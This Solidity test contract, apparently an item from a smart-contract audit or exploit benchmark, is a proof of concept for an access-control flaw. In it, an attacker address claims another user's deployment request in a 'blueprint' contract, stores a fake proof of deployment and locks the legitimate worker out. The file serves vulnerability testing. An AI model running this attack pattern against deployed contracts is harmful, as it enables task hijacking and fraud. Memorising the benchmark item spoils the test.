// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L12_r1 is ExhibitHarness {
    address constant WORKER = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant USER = address(0xCAFE);
    bytes32 constant PROJ1 = keccak256("proj1");
    bytes32 constant PROJ2 = keccak256("proj2");
    string constant BASE64 = "eyJ0eXBlIjoiREEifQ==";
    string constant SERVER = "https://app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(WORKER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        vm.startPrank(USER);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(PROJ1, BASE64, SERVER);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(PROJ2, BASE64, SERVER);
        vm.stopPrank();

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", PROJ1, req1)
        );
        assertTrue(okBefore, "worker claim before failed");

        vm.prank(ATTACKER);
        bool claimed = blueprint.submitDeploymentRequest(PROJ2, req2);
        assertTrue(claimed, "attacker claim failed");

        vm.prank(ATTACKER);
        blueprint.submitProofOfDeployment(PROJ2, req2, "fake-proof");
        assertEq(blueprint.getDeploymentProof(req2), "fake-proof", "fake proof not stored");

        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, ATTACKER, "attacker not assigned");

        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", PROJ2, req2)
        );
        assertFalse(okAfter, "worker claim after should revert");
    }
}
